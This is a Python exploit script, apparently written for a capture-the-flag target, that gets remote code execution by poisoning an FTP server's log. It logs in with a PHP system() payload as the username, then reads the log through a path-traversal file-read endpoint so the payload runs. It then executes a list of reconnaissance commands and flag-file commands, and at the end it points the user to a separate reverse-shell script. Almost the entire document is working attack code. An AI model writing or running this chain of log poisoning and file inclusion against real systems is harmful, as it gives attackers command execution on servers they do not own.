#!/usr/bin/env python3
"""
Direct script execution via log poisoning
Attempts to execute /home/rceflag and capture output
"""

import ftplib
import requests
import time
import re

FTP_HOST = "10.124.1.235"
FTP_PORT = 21
WEB_URL = "http://10.124.1.235/api/read.php?file=../../../../../../../var/log/vsftpd.log"

def execute_and_capture(command):
    """Execute command and try to capture output from log"""
    # Use a unique marker to identify our output
    marker = f"EXEC_{int(time.time())}"
    payload = f"<?php echo '{marker}'; system('{command}'); echo '{marker}'; ?>"
    
    print(f"[*] Executing: {command}")
    print(f"[*] Marker: {marker}")
    
    try:
        # Poison the log
        ftp = ftplib.FTP()
        ftp.connect(FTP_HOST, FTP_PORT, timeout=10)
        try:
            ftp.login(payload, "password")
        except:
            pass
        ftp.quit()
        
        # Wait for log write
        time.sleep(2)
        
        # Fetch log content
        response = requests.get(WEB_URL, timeout=10)
        if response.status_code == 200:
            content = response.text
            print(f"[+] Log retrieved (length: {len(content)})")
            
            # Try to extract output between markers
            pattern = f"{marker}(.*?){marker}"
            matches = re.findall(pattern, content, re.DOTALL)
            
            if matches:
                print(f"[+] Command output:")
                for match in matches:
                    output = match.strip()
                    if output:
                        print(f"{output}")
                return matches
            else:
                # Fallback: look for the marker and extract surrounding content
                print(f"[*] Full log content (last 1000 chars):")
                print(content[-1000:])
                return [content]
        else:
            print(f"[-] HTTP {response.status_code}")
            return None
            
    except Exception as e:
        print(f"[-] Error: {e}")
        return None

def main():
    print("=== Direct Script Execution ===")
    print(f"Target: {FTP_HOST}")
    
    # Commands to try
    commands = [
        # Check if the script exists
        "ls -la /home/rceflag",
        
        # Check permissions
        "stat /home/rceflag",
        
        # Try to execute it
        "/home/rceflag",
        
        # Try with bash
        "bash /home/rceflag",
        
        # Try with different paths
        "cd /home && ./rceflag",
        
        # Check what's in /home
        "ls -la /home/",
        
        # Try to find any flag files
        "find /home -name '*flag*' 2>/dev/null",
        "find /home -name 'rce*' 2>/dev/null",
        
        # Check current user and permissions
        "whoami && id",
        
        # Check if we can read the script
        "cat /home/rceflag",
    ]
    
    print(f"[*] Will execute {len(commands)} commands...")
    
    for i, cmd in enumerate(commands, 1):
        print(f"\n=== Command {i}/{len(commands)} ===")
        result = execute_and_capture(cmd)
        
        if result and any(result):
            print("[+] Got output!")
        else:
            print("[-] No clear output captured")
        
        time.sleep(1)  # Brief pause between commands
    
    print(f"\n[*] All commands executed.")
    print(f"[*] If you didn't see the flag, try the reverse shell:")
    print(f"   python reverse_shell.py")

if __name__ == "__main__":
    main()
